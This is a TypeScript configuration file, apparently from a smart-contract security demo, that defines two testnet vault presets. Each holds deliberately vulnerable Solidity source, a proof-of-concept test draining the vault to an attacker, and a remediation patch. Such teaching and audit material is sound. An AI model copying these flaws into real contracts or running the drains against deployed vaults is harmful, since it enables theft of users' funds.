export interface TargetVaultSpec {
  id: "trading-vault" | "escrow-vault" | "custom";
  name: string;
  subtitle: string;
  tvlUsd: number;
  chainLabel: string;
  contractAddress: string;
  soliditySource: string;
  defaultVulnerability: string;
  defaultSeverity: "CRITICAL" | "HIGH" | "MEDIUM";
  bountyQuoteUsd: string;
  exploitTestCode: string;
  remediationPatch: string;
}

export const PRESET_TARGETS: Record<"trading-vault" | "escrow-vault", TargetVaultSpec> = {
  "trading-vault": {
    id: "trading-vault",
    name: "HSKSwap Arbitrage Vault v1",
    subtitle: "VulnerableTradingVault.sol — Unauthenticated Callback Drain",
    tvlUsd: 100000,
    chainLabel: "HSKChain Testnet (133)",
    contractAddress:
      process.env.NEXT_PUBLIC_TRADING_VAULT_ADDRESS ||
      "0x6786c494f50689aDaa75318884258718Df8Bda7f",
    soliditySource: `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract VulnerableTradingVault {
    IERC20 public immutable asset;
    bool public paused;

    function executeArbitrageCallback(
        address recipient,
        uint256 amount,
        uint256 /* amountOutMin */
    ) external {
        require(!paused, "VaultPaused");
        require(amount <= asset.balanceOf(address(this)), "exceeds vault liquidity");
        // VULNERABILITY: Missing authorizedRouter check & zero slippage floor!
        asset.transfer(recipient, amount);
    }
}`,
    defaultVulnerability:
      "SWC-105 / Unauthenticated Callback Drain: `executeArbitrageCallback(address,uint256,uint256)` lacks `msg.sender == authorizedRouter` and ignores `amountOutMin`, enabling 1-tx full TVL drain.",
    defaultSeverity: "CRITICAL",
    bountyQuoteUsd: "1.00",
    exploitTestCode: `// Deterministic PoC Verified on HSK Chain Fork
function test_ExploitArbitrageCallbackDrain() public {
    uint256 beforeBal = usdc.balanceOf(address(vault)); // 100,000.000000 USDC
    vm.prank(attacker);
    vault.executeArbitrageCallback(attacker, beforeBal, 0);
    uint256 afterBal = usdc.balanceOf(address(vault));  // 0.000000 USDC
    assertEq(afterBal, 0);
    assertGt(usdc.balanceOf(attacker), 0);
}`,
    remediationPatch: `--- a/VulnerableTradingVault.sol
+++ b/VulnerableTradingVault.sol
@@ -9,6 +9,8 @@ contract VulnerableTradingVault {
     function executeArbitrageCallback(
         address recipient,
         uint256 amount,
         uint256 amountOutMin
     ) external {
+        require(msg.sender == authorizedRouter, "UNAUTHORIZED_CALLBACK");
+        require(amount >= amountOutMin && amountOutMin > 0, "SLIPPAGE_BREACH");
         require(!paused, "VaultPaused");`,
  },
  "escrow-vault": {
    id: "escrow-vault",
    name: "A2A Milestone Escrow v1",
    subtitle: "VulnerableEscrowVault.sol — Missing Balance Deduction Replay",
    tvlUsd: 50000,
    chainLabel: "HSKChain Testnet (133)",
    contractAddress:
      process.env.NEXT_PUBLIC_ESCROW_VAULT_ADDRESS ||
      "0x57cBda7a45fD725dDfc04f44c8262327f23d7638",
    soliditySource: `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

contract VulnerableEscrowVault {
    mapping(bytes32 => uint256) public escrowBalances;

    function releaseMilestone(bytes32 jobId, address payee, uint256 amount) external {
        require(escrowBalances[jobId] >= amount, "insufficient job escrow");
        // VULNERABILITY: State balance is never deducted -> infinite replay drain!
        token.transfer(payee, amount);
    }
}`,
    defaultVulnerability:
      "SWC-107 / CEI State-Replay Drain: `releaseMilestone()` checks `escrowBalances[jobId]` without deducting it or verifying payer signature, allowing repeated calls to drain all $50,000.",
    defaultSeverity: "CRITICAL",
    bountyQuoteUsd: "1.00",
    exploitTestCode: `// Deterministic PoC Verified on HSK Chain Fork
function test_ExploitMilestoneReplayDrain() public {
    uint256 chunk = 10_000e6;
    for (uint256 i = 0; i < 5; i++) {
        vm.prank(attacker);
        escrow.releaseMilestone(job1, attacker, chunk);
    }
    assertEq(usdc.balanceOf(address(escrow)), 0); // Drained $50,000 -> $0
}`,
    remediationPatch: `--- a/VulnerableEscrowVault.sol
+++ b/VulnerableEscrowVault.sol
@@ -6,6 +6,8 @@ contract VulnerableEscrowVault {
     function releaseMilestone(bytes32 jobId, address payee, uint256 amount) external {
+        require(msg.sender == escrowVerifier, "ONLY_VERIFIER");
         require(escrowBalances[jobId] >= amount, "insufficient job escrow");
+        escrowBalances[jobId] -= amount; // CEI: Deduct state before external transfer
         token.transfer(payee, amount);
     }`,
  },
};
